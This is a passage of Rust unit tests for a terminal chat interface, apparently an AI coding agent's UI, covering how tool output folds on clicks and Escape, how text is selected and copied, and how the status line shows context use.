    let seen = t.rows().join("\n");
    assert!(
        seen.contains("* Read long.txt  row 79") && !seen.contains("row 50"),
        "{seen}"
    );
    // Escape does the same, with words in the message box too, and only then what it always does.
    t.s.paste("and");
    open(&mut t);
    t.press(KeyCode::Esc);
    assert!(!t.rows().join("\n").contains("row 50"));
    assert_eq!((t.s.editor.text(), t.s.chat.hints()), ("and", false));
    t.press(KeyCode::Esc);
    assert!(t.s.chat.hints());
    // While a turn runs it is that which Escape stops.
    open(&mut t);
    t.on(Event::Busy);
    assert!(first(&mut t).contains("click closes"));
    t.press(KeyCode::Esc);
    assert!(t.rows().join("\n").contains("row 50"));
    // Marking words in it folds nothing.
    t.on(Event::Idle { aborted: false });
    t.mouse(MouseEventKind::Down(LEFT), 3, 4);
    t.mouse(MouseEventKind::Drag(LEFT), 9, 6);
    t.mouse(MouseEventKind::Up(LEFT), 9, 6);
    assert!(t.rows().join("\n").contains("row 50"));
}

#[test]
fn a_click_closes_what_is_open_from_anywhere_in_it() {
    let mut t = T::new();
    t.on(Event::Answer { text: numbered(20) });
    t.on(bash("a", "cat long.txt"));
    let long: String = (0..80).map(|n| format!("row {n} of it\n")).collect();
    t.on(end("a", true, &long, 9));
    t.on(Event::Answer { text: numbered(20) });
    let call = t.s.chat.entries.len() - 2;
    t.draw();
    let open = |t: &mut T, up: usize| {
        t.s.chat.now += 1000;
        if !t.s.is_open(call) {
            t.s.fold(call);
        }
        t.s.up = up;
        t.draw();
    };
    // With its first line in view, that stays where it is.
    open(&mut t, 106);
    let line = t.row_with("$ cat long.txt");
    assert!(line > 0);
    let row = t.row_with("row 5 of it");
    t.mouse(MouseEventKind::Down(LEFT), 6, row);
    t.draw();
    assert!(t.s.is_open(call), "it waits until the button is up");
    t.mouse(MouseEventKind::Up(LEFT), 6, row);
    assert!(!t.s.is_open(call));
    assert_eq!(t.row_with("Read long.txt"), line);
    // With that further up it is at the top then, where the eyes find it.
    open(&mut t, 60);
    tap(&mut t, 6, 9, 1);
    assert!(!t.s.is_open(call));
    let seen = t.rows().join("\n");
    assert!(
        seen.contains("Read long.txt") && !seen.contains("row 50"),
        "{seen}"
    );
    // Two clicks take a word and three the line, and it is open as before.
    open(&mut t, 60);
    let row = t.row_with("row 50 of it");
    let before = t.rows();
    tap(&mut t, 6, row, 2);
    assert_eq!(t.copied.pop().unwrap(), "50");
    assert!(t.s.is_open(call));
    assert_eq!(t.row_with("row 50 of it"), row);
    assert_eq!(t.rows()[..8], before[..8]);
    // The next click only takes that away, and the one after it closes.
    tap(&mut t, 6, row, 1);
    assert!(t.s.is_open(call) && t.s.selection.is_none());
    tap(&mut t, 6, row, 1);
    assert!(!t.s.is_open(call));
    open(&mut t, 60);
    tap(&mut t, 6, row, 3);
    assert_eq!(t.copied.pop().unwrap(), "row 50 of it");
    assert!(t.s.is_open(call));
    tap(&mut t, 6, row, 1);
    // A drag marks, also one that comes back to where it began, and so does nothing else.
    t.s.chat.now += 1000;
    t.mouse(MouseEventKind::Down(LEFT), 2, row);
    t.mouse(MouseEventKind::Drag(LEFT), 9, row);
    t.mouse(MouseEventKind::Up(LEFT), 9, row);
    assert_eq!(t.copied.pop().unwrap(), "row 50 o");
    tap(&mut t, 6, row, 1);
    t.s.chat.now += 1000;
    t.mouse(MouseEventKind::Down(LEFT), 2, row);
    t.mouse(MouseEventKind::Drag(LEFT), 9, row);
    t.mouse(MouseEventKind::Drag(LEFT), 2, row);
    t.mouse(MouseEventKind::Up(LEFT), 2, row);
    assert!(t.s.is_open(call));
    // Nor does the wheel with the button down.
    t.s.chat.now += 1000;
    t.mouse(MouseEventKind::Down(LEFT), 6, row);
    t.mouse(MouseEventKind::ScrollUp, 6, row);
    t.mouse(MouseEventKind::Up(LEFT), 6, row);
    assert!(t.s.is_open(call));
    // A drag that some terminals tell of within the same cell is a click.
    open(&mut t, 60);
    tap(&mut t, 6, row, 1);
    open(&mut t, 60);
    t.mouse(MouseEventKind::Down(LEFT), 6, row);
    t.mouse(MouseEventKind::Drag(LEFT), 6, row);
    t.mouse(MouseEventKind::Up(LEFT), 6, row);
    assert!(!t.s.is_open(call));
}

#[test]
fn a_file_of_the_folder_is_named_from_there() {
    let mut t = T::new();
    t.s.chat.cwd = "/home/me/real".into();
    let edit = Event::ToolStart {
        id: "a".into(),
        tool: "edit".into(),
        args: "/home/me/real/game/main.blood".into(),
    };
    t.on(edit);
    t.on(end("a", true, "@@ -1,2 +1,3 @@\n a\n+b\n c", 9));
    assert!(t.rows()[t.row_with("main.blood") as usize].contains("Edited game/main.blood"));
    let at = t.s.chat.entries.len() - 1;
    t.s.fold(at);
    let seen = t.rows().join("\n");
    assert!(
        seen.contains(" edit game/main.blood") && !seen.contains("/home/me"),
        "{seen}"
    );
}

/// The lines under the conversation are text like all else: the folder and the title, what is being
/// written, and what goes on.
#[test]
fn what_stands_around_the_message_box_is_selected_and_copied() {
    let mut t = T::new();
    t.size = (76, 24);
    t.on(Event::Title {
        text: "Fix the cart".into(),
    });
    t.on(Event::User { text: "go".into() });
    t.on(Event::Busy);
    t.s.chat.now += 9_000;
    t.rows();
    let double = |t: &mut T, col: u16, row: u16| {
        t.s.chat.now += 5_000;
        t.rows();
        t.click(col, row);
        t.rows();
        t.click(col, row);
        t.rows();
    };
    let at = |t: &mut T, words: &str| {
        let rows = t.rows();
        let row = rows.iter().rposition(|r| r.contains(words));
        let row = row.unwrap_or_else(|| panic!("no {words} in {rows:#?}"));
        let col = crate::line::width_of(rows[row].split(words).next().unwrap());
        (col as u16, row as u16)
    };
    // A word of the title, and then all of the line.
    let (col, row) = at(&mut t, "cart");
    double(&mut t, col + 1, row);
    assert_eq!(t.copied.pop().as_deref(), Some("cart"));
    t.click(col + 1, row);
    let line = t.copied.pop().unwrap();
    assert!(line.starts_with("~/shop · Fix the cart"), "{line}");
    // What is told of that doesn't take the place of what is selected.
    t.s.chat.now += 5_000;
    let (col, row) = at(&mut t, "Working");
    double(&mut t, col, row);
    assert_eq!(t.copied.pop().as_deref(), Some("Working"));
    assert!(t.rows().last().unwrap().contains("Working"));
    // The line counts on while the button is down, and what is selected is what was there.
    t.s.chat.now += 1_000;
    let to = at(&mut t, ", Esc stops").0;
    let was = t.rows()[row as usize].clone();
    t.mouse(MouseEventKind::Down(LEFT), col, row);
    t.mouse(MouseEventKind::Drag(LEFT), to - 1, row);
    t.s.chat.now += 60_000;
    assert_eq!(
        marked(&mut t, row),
        was[was.find("Working").unwrap()..was.find(", Esc").unwrap()]
    );
    t.mouse(MouseEventKind::Up(LEFT), to - 1, row);
    assert!(was.contains(&t.copied.pop().unwrap()));
    // It stays marked afterwards, whatever the time is by then.
    t.s.chat.now += 60_000;
    assert!(
        marked(&mut t, row).starts_with("Working 2m"),
        "{}",
        marked(&mut t, row)
    );
    // What wraps in the message box is one line.
    let text =
        "one two three four five six seven eight nine ten eleven twelve thirteen fourteen fifteen";
    t.s.editor.set(text);
    t.s.typed();
    let (a, b) = (at(&mut t, "two three"), at(&mut t, "fifteen"));
    assert!(b.1 > a.1);
    t.mouse(MouseEventKind::Down(LEFT), a.0, a.1);
    t.mouse(MouseEventKind::Drag(LEFT), b.0 + 6, b.1);
    t.rows();
    t.mouse(MouseEventKind::Up(LEFT), b.0 + 6, b.1);
    assert_eq!(t.copied.pop().as_deref(), Some(&text[4..]));
    // A plain click only goes there, and a key takes the mark away.
    t.s.chat.now += 5_000;
    t.click(a.0, a.1);
    assert!(t.copied.is_empty() && !t.s.selects());
    assert_eq!(t.s.editor.caret(), 4);
    double(&mut t, a.0, a.1);
    assert_eq!(t.copied.pop().as_deref(), Some("two"));
    t.press(KeyCode::End);
    assert!(!t.s.selects());
}

/// The cells of a row that show as marked.
fn marked(t: &mut T, row: u16) -> String {
    let mut buf = Buffer::empty(Rect::new(0, 0, t.size.0, t.size.1));
    t.s.draw(&mut buf);
    let cell = |x| &buf[(x, row)];
    let all = (0..t.size.0).filter(|x| cell(*x).modifier.contains(Modifier::REVERSED));
    all.map(|x| cell(x).symbol().to_owned()).collect()
}

/// The bottom line counts to where the conversation is compacted, which the list of models doesn't
/// have. It says so where there is room, and never in the place of the keys.
#[test]
fn the_bottom_line_says_what_the_context_counts_to() {
    let mut t = T::new();
    let last = |t: &mut T, width: u16| {
        t.size.0 = width;
        t.rows().pop().unwrap()
    };
    let wide = last(&mut t, 130);
    assert!(wide.contains("12.3k/160k until it compacts"), "{wide}");
    assert!(wide.contains("/ commands"), "{wide}");
    let slim = last(&mut t, 80);
    assert!(slim.contains("12.3k/160k"), "{slim}");
}
